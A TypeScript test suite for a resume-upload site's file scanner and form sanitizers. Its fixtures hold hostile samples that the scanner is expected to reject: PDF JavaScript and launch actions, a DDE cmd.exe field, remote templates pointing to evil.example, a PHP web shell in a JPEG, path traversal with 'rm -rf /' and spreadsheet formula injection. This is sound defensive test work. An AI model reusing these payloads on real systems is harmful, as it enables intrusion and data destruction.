import { deflateRawSync, deflateSync } from "node:zlib";
import { describe, expect, it } from "vitest";

import { csvEscape } from "@/data/admin";
import { checkOrigin, cleanLine, cleanText, cleanUrl } from "@/lib/form-security";
import { sanitizeFileName, scanUpload } from "@/lib/upload-security";

const LIMITS = { min: 200, max: 5 * 1024 * 1024 };
const enc = new TextEncoder();
const bytes = (text: string) => Uint8Array.from(text, (char) => char.charCodeAt(0) & 0xff);
const utf16 = (text: string) => [...text].map((char) => `${char}\u0000`).join("");
const pad = (text: string, size = 400) => text + " ".repeat(Math.max(0, size - text.length));

const scan = (name: string, data: Uint8Array) =>
  scanUpload(
    {
      name,
      size: data.byteLength,
      data: data.buffer.slice(data.byteOffset, data.byteOffset + data.byteLength) as ArrayBuffer,
    },
    LIMITS,
  );

const pdf = (body = "/Type /Catalog /Pages 2 0 R") =>
  bytes(
    pad(`%PDF-1.7\n1 0 obj\n<< ${body} >>\nendobj\n`) + "\ntrailer\n<< /Root 1 0 R >>\n%%EOF\n",
  );

/** A minimal ZIP (no CRCs — the scanner doesn't need them). */
function zip(files: Record<string, string>, deflate = false) {
  const parts: Uint8Array[] = [];
  const central: Uint8Array[] = [];
  let offset = 0;
  for (const [name, content] of Object.entries(files)) {
    const nameBytes = enc.encode(name);
    const raw = enc.encode(content);
    const data = deflate ? new Uint8Array(deflateRawSync(raw)) : raw;
    const local = new DataView(new ArrayBuffer(30));
    local.setUint32(0, 0x04034b50, true);
    local.setUint16(8, deflate ? 8 : 0, true);
    local.setUint32(18, data.length, true);
    local.setUint32(22, raw.length, true);
    local.setUint16(26, nameBytes.length, true);
    parts.push(new Uint8Array(local.buffer), nameBytes, data);
    const dir = new DataView(new ArrayBuffer(46));
    dir.setUint32(0, 0x02014b50, true);
    dir.setUint16(10, deflate ? 8 : 0, true);
    dir.setUint32(20, data.length, true);
    dir.setUint32(24, raw.length, true);
    dir.setUint16(28, nameBytes.length, true);
    dir.setUint32(42, offset, true);
    central.push(new Uint8Array(dir.buffer), nameBytes);
    offset += 30 + nameBytes.length + data.length;
  }
  const centralSize = central.reduce((sum, part) => sum + part.length, 0);
  const end = new DataView(new ArrayBuffer(22));
  end.setUint32(0, 0x06054b50, true);
  end.setUint16(8, Object.keys(files).length, true);
  end.setUint16(10, Object.keys(files).length, true);
  end.setUint32(12, centralSize, true);
  end.setUint32(16, offset, true);
  const all = [...parts, ...central, new Uint8Array(end.buffer)];
  const out = new Uint8Array(all.reduce((sum, part) => sum + part.length, 0));
  let at = 0;
  for (const part of all) {
    out.set(part, at);
    at += part.length;
  }
  return out;
}

const DOCX = {
  "[Content_Types].xml":
    '<?xml version="1.0"?><Types><Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>',
  "word/document.xml": pad(
    "<w:document><w:body><w:p><w:r><w:t>Jane Doe — Excel VBA, OSHA 30</w:t></w:r></w:p></w:body></w:document>",
  ),
  "word/_rels/document.xml.rels":
    '<Relationships><Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://linkedin.com/in/jane" TargetMode="External"/></Relationships>',
};

/** A real (minimal) Word 97–2003 compound file with the given stream names. */
function cfb(names: string[], body = "") {
  const sector = 512;
  const out = new Uint8Array(sector * 3);
  const view = new DataView(out.buffer);
  out.set([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]);
  view.setUint16(0x18, 0x3e, true);
  view.setUint16(0x1a, 3, true);
  view.setUint16(0x1c, 0xfffe, true);
  view.setUint16(0x1e, 9, true);
  view.setUint16(0x20, 6, true);
  view.setUint32(0x2c, 1, true); // one FAT sector
  view.setUint32(0x30, 1, true); // directory starts at sector 1
  view.setUint32(0x38, 4096, true);
  view.setUint32(0x3c, 0xfffffffe, true);
  view.setUint32(0x44, 0xfffffffe, true);
  for (let i = 0; i < 109; i++) view.setUint32(0x4c + i * 4, i === 0 ? 0 : 0xffffffff, true);
  // FAT (sector 0): itself, then the one-sector directory chain.
  const fat = sector;
  for (let i = 0; i < 128; i++) view.setUint32(fat + i * 4, 0xffffffff, true);
  view.setUint32(fat, 0xfffffffd, true);
  view.setUint32(fat + 4, 0xfffffffe, true);
  // Directory (sector 1): up to 4 entries.
  ["Root Entry", ...names].slice(0, 4).forEach((name, index) => {
    const entry = sector * 2 + index * 128;
    [...name].forEach((char, i) => view.setUint16(entry + i * 2, char.charCodeAt(0), true));
    view.setUint16(entry + 64, (name.length + 1) * 2, true);
    out[entry + 66] = index === 0 ? 5 : 2;
  });
  return new Uint8Array([...out, ...bytes(pad(body, 300))]);
}

/** A tiny but structurally real JPEG / PNG / HEIC header plus pixel-ish data. */
const jpeg = (extra = "") =>
  bytes("\xff\xd8\xff\xe0\u0000\u0010JFIF\u0000" + "\u0080".repeat(400) + extra + "\xff\xd9");
const png = () =>
  bytes("\x89PNG\r\n\x1a\n\u0000\u0000\u0000\rIHDR" + "\u0001".repeat(400) + "IEND\xaeB`\x82");
const heic = () =>
  bytes("\u0000\u0000\u0000\u0018ftypheic\u0000\u0000\u0000\u0000mif1heic" + "\u0002".repeat(400));

/** Binary that happens to contain "/JS " — as compressed image data can. */
const noisyStream = `stream\n${"\u00b7\u0091".repeat(300)}/JS \u0005/JavaScript\u0006${"\u00a0".repeat(300)}\nendstream`;

/** A PDF whose dictionaries live in a compressed object stream (PDF 1.5+). */
const objStmPdf = (inner: string, extra = "") => {
  const data = latin1(new Uint8Array(deflateSync(enc.encode(inner))));
  return bytes(
    `%PDF-1.7\n${extra}4 0 obj\n<< /Type /ObjStm /N 1 /First 4 /Filter /FlateDecode /Length ${data.length} >>\nstream\n${data}\nendstream\nendobj\n${" ".repeat(200)}\ntrailer\n<< /Root 1 0 R >>\n%%EOF\n`,
  );
};
const latin1 = (data: Uint8Array) => String.fromCharCode(...data);

describe("upload security: accepts real resumes and photos", () => {
  const accepted = async (name: string, data: Uint8Array, ext?: string) => {
    const result = await scan(name, data);
    expect(result.ok, result.ok ? "" : result.detail).toBe(true);
    if (result.ok && ext) expect(result.ext).toBe(ext);
    return result;
  };

  it("accepts a clean PDF", async () => {
    const result = await accepted("Jane Doe Resume.pdf", pdf());
    if (result.ok) {
      expect(result.mime).toBe("application/pdf");
      expect(result.sha256).toMatch(/^[0-9a-f]{64}$/);
    }
  });
  it("doesn't mistake binary image or font data for PDF JavaScript", () =>
    accepted(
      "resume.pdf",
      bytes(
        pad(`%PDF-1.7\n5 0 obj\n<< /Length 900 >>\n${noisyStream}\nendobj\n`) + "trailer\n%%EOF\n",
      ),
    ));
  it("accepts a modern PDF with clean compressed object streams", () =>
    accepted("resume.pdf", objStmPdf("1 0 << /Type /Catalog /Pages 2 0 R >>")));
  it("accepts a permission-locked PDF whose structure can still be inspected", () =>
    accepted("resume.pdf", pdf("/Type /Catalog /Pages 2 0 R /Encrypt 5 0 R")));
  it("accepts PDFs with extra bytes after the end marker", () =>
    accepted("resume.pdf", new Uint8Array([...pdf(), ...new Uint8Array(3000)])));

  it("accepts a clean .docx (stored and compressed) with a LinkedIn hyperlink", async () => {
    await accepted("resume.docx", zip(DOCX));
    await accepted("resume.docx", zip(DOCX, true));
  });
  it("accepts a .docx with printer settings, SVG icons, charts and a local template", () =>
    accepted(
      "resume.docx",
      zip({
        ...DOCX,
        "word/printerSettings/printerSettings1.bin": "x".repeat(50),
        "word/media/image2.svg":
          '<svg xmlns="http://www.w3.org/2000/svg"><path d="M0 0h24"/></svg>',
        "word/embeddings/Microsoft_Excel_Worksheet.xlsx": latin1(
          zip({ "[Content_Types].xml": "<Types/>", "xl/workbook.xml": "<workbook/>" }),
        ),
        "word/_rels/settings.xml.rels":
          '<Relationships><Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="file:///C:\\Users\\jane\\AppData\\Roaming\\Microsoft\\Templates\\Resume.dotx" TargetMode="External"/></Relationships>',
      }),
    ));
  it("accepts Office Online's document2.xml main part", () =>
    accepted(
      "resume.docx",
      zip({
        "[Content_Types].xml":
          '<Types><Override ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml" PartName="/word/document2.xml"/></Types>',
        "word/document2.xml": pad("<w:document><w:body/></w:document>"),
      }),
    ));
  it("accepts a .doc with the empty object folder most Word 97–2003 files have", () =>
    accepted("resume.doc", cfb(["WordDocument", "1Table", "ObjectPool"])));
  it("accepts a .doc that merely mentions VBA or macros as skills", () =>
    accepted("resume.doc", cfb(["WordDocument", "1Table"], utf16("Skills: Excel VBA, Macros"))));
  it("accepts a Word file whose extension is the other Word format, saved correctly", async () => {
    await accepted("resume.doc", zip(DOCX), "docx");
    await accepted("resume.docx", cfb(["WordDocument"]), "doc");
  });

  it("accepts UTF-8, Notepad 'Unicode' (UTF-16) and older Windows text", async () => {
    await accepted("resume.txt", enc.encode(pad("Jane Doe — Safety Technician, OSHA 30 ✓")));
    await accepted("resume.txt", bytes("\xff\xfe" + utf16(pad("Jane Doe, CPR / First Aid"))));
    await accepted("resume.txt", bytes(pad("Jos\xe9 Pe\xf1a \x96 Welder, AWS D1.1")));
  });
  it("accepts photos of a resume, saved under their real format", async () => {
    await accepted("IMG_1234.JPG", jpeg(), "jpg");
    await accepted("resume.jpeg", jpeg(), "jpeg");
    await accepted("scan.png", png(), "png");
    await accepted("IMG_5678.HEIC", heic(), "heic");
    await accepted("photo.jpg", png(), "png"); // a PNG labeled .jpg
  });
});

describe("upload security: rejects malicious or disguised files", () => {
  const rejected = async (name: string, data: Uint8Array, detail: RegExp) => {
    const result = await scan(name, data);
    expect(result.ok).toBe(false);
    if (!result.ok) expect(result.detail).toMatch(detail);
  };

  it("rejects the EICAR antivirus test file", () =>
    rejected(
      "resume.txt",
      bytes(pad("X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*")),
      /EICAR/,
    ));
  it("rejects a PDF with JavaScript, including hex-obfuscated names", async () => {
    await rejected(
      "cv.pdf",
      pdf("/OpenAction << /S /JavaScript /JS (app.alert(1)) >>"),
      /JavaScript/,
    );
    await rejected("cv.pdf", pdf("/OpenAction << /S /J#61vaScript >>"), /JavaScript/);
  });
  it("rejects JavaScript hidden inside a compressed object stream", () =>
    rejected("cv.pdf", objStmPdf("1 0 << /S /JavaScript /JS (app.alert(1)) >>"), /JavaScript/));
  it("rejects PDF launch actions, embedded files and locked PDFs that can't be inspected", async () => {
    await rejected("cv.pdf", pdf("/AA << /O << /S /Launch /F (cmd.exe) >> >>"), /launch/);
    await rejected("cv.pdf", pdf("/Names << /EmbeddedFiles 3 0 R >>"), /embedded file/);
    const locked = bytes(
      `%PDF-1.7\n4 0 obj\n<< /Type /ObjStm /N 1 /First 4 /Filter /FlateDecode /Length 40 >>\nstream\n${"\u00ee".repeat(40)}\nendstream\nendobj\ntrailer\n<< /Encrypt 9 0 R >>\n${" ".repeat(200)}%%EOF\n`,
    );
    await rejected("cv.pdf", locked, /encrypted/);
  });
  it("rejects a Windows program renamed to .pdf", () =>
    rejected(
      "resume.pdf",
      bytes(
        "MZ\x90\u0000\u0003\u0000" +
          "\u0000".repeat(300) +
          "This program cannot be run in DOS mode",
      ),
      /Windows executable/,
    ));
  it("rejects text renamed as a PDF, and unsupported extensions", async () => {
    await rejected("resume.pdf", enc.encode(pad("just some text")), /content is txt/);
    await rejected("resume.zip", zip(DOCX), /not accepted/);
  });
  it("rejects double extensions, dangerous names and bidi tricks", async () => {
    await rejected("resume.pdf.exe", pdf(), /dangerous extension/);
    await rejected("resume.exe.pdf", pdf(), /dangerous extension/);
    await rejected("resume\u202Efdp.exe", pdf(), /bidi/);
    await rejected("../../etc/resume.pdf", pdf(), /traversal/);
  });
  it("rejects Word files with macros, ActiveX or embedded objects", async () => {
    await rejected("cv.docx", zip({ ...DOCX, "word/vbaProject.bin": "x" }), /macros/);
    await rejected("cv.docx", zip({ ...DOCX, "word/activeX/activeX1.xml": "<x/>" }), /ActiveX/);
    await rejected(
      "cv.docx",
      zip({ ...DOCX, "word/embeddings/oleObject1.bin": "x" }),
      /embedded object/,
    );
    await rejected(
      "cv.docx",
      zip({
        ...DOCX,
        "word/embeddings/Book1.xlsx": latin1(
          zip({ "[Content_Types].xml": "<Types/>", "xl/vbaProject.bin": "x" }),
        ),
      }),
      /embedded workbook/,
    );
    await rejected(
      "cv.docx",
      zip({
        ...DOCX,
        "[Content_Types].xml":
          '<Types><Default ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/></Types>',
      }),
      /macro-enabled/,
    );
  });
  it("rejects remote template injection, frames and DDE field attacks", async () => {
    await rejected(
      "cv.docx",
      zip({
        ...DOCX,
        "word/_rels/settings.xml.rels":
          '<Relationships><Relationship Id="r9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://evil.example/t.dotm" TargetMode="External"/></Relationships>',
      }),
      /external attachedTemplate/,
    );
    await rejected(
      "cv.docx",
      zip({
        ...DOCX,
        "word/_rels/webSettings.xml.rels":
          '<Relationships><Relationship Id="r2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/frame" Target="https://evil.example/x.html" TargetMode="External"/></Relationships>',
      }),
      /external frame/,
    );
    await rejected(
      "cv.docx",
      zip({
        ...DOCX,
        "word/header1.xml": pad(
          '<w:hdr><w:instrText> DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc"</w:instrText></w:hdr>',
        ),
      }),
      /DDE/,
    );
    await rejected(
      "cv.docx",
      zip({ ...DOCX, "word/media/icon.svg": '<svg onload="alert(1)"></svg>' }),
      /SVG/,
    );
  });
  it("rejects path traversal inside a Word file and ZIPs that aren't Word documents", async () => {
    await rejected("cv.docx", zip({ ...DOCX, "../../evil.sh": "rm -rf /" }), /traversal/);
    await rejected("cv.docx", zip({ "readme.txt": pad("hello") }), /not a Word document/);
  });
  it("rejects legacy Word files with macros, the Equation Editor exploit or packaged files", async () => {
    await rejected("cv.doc", cfb(["WordDocument", "Macros", "_VBA_PROJECT_CUR"]), /VBA/);
    await rejected("cv.doc", cfb(["WordDocument", "Equation Native"]), /Equation/);
    await rejected("cv.doc", cfb(["WordDocument", "\u0001Ole10Native"]), /packaged/);
    await rejected("cv.doc", cfb(["Workbook"]), /not a Word document/); // an Excel/MSI file renamed
    await rejected("cv.docx", cfb(["EncryptionInfo", "EncryptedPackage"]), /encrypted/);
  });
  it("rejects web shells hidden in photos and web pages saved as text", async () => {
    await rejected("photo.jpg", jpeg("<?php system($_GET['c']); ?>"), /script hidden in image/);
    await rejected("resume.txt", enc.encode(pad("<script>fetch('//evil')</script>")), /script/);
  });
  it("rejects files that are too small or too large", async () => {
    await rejected("resume.pdf", bytes("%PDF-1.7 %%EOF"), /size/);
    const result = await scanUpload(
      { name: "big.pdf", size: 6e6, data: new ArrayBuffer(6e6) },
      LIMITS,
    );
    expect(result.ok).toBe(false);
  });
});

describe("form security helpers", () => {
  it("cleans names and text", () => {
    expect(sanitizeFileName("../My\u202E Résumé (final).PDF", "pdf")).toBe("My R_sum_ (final).pdf");
    expect(cleanLine("Jane\u0000\u200B  Doe\r\nBcc: x@y.z", 100)).toBe("Jane Doe Bcc: x@y.z");
    expect(cleanText("Line 1\r\n\r\n\r\n\r\nLine 2\u202E", 100)).toBe("Line 1\n\nLine 2");
  });
  it("only keeps http(s) links without credentials", () => {
    expect(cleanUrl("linkedin.com/in/jane")).toBe("https://linkedin.com/in/jane");
    expect(cleanUrl("javascript:alert(1)")).toBe("");
    expect(cleanUrl("https://user:pass@evil.example")).toBe("");
  });
  it("refuses forms posted from other websites", () => {
    const headers = (origin?: string) => (name: string) =>
      ({ origin, host: "www.rightanglesolutionsinc.com" })[name as "origin" | "host"];
    expect(checkOrigin(headers("https://www.rightanglesolutionsinc.com"))).toBe(true);
    expect(checkOrigin(headers(undefined))).toBe(true);
    expect(checkOrigin(headers("https://evil.example"))).toBe(false);
  });
  it("neutralizes spreadsheet formulas in CSV exports", () => {
    expect(csvEscape('=HYPERLINK("http://evil")')).toBe(`"'=HYPERLINK(""http://evil"")"`);
    expect(csvEscape("@SUM(A1)")).toBe("'@SUM(A1)");
    expect(csvEscape("Jane")).toBe("Jane");
    expect(csvEscape(-5)).toBe("-5");
  });
});
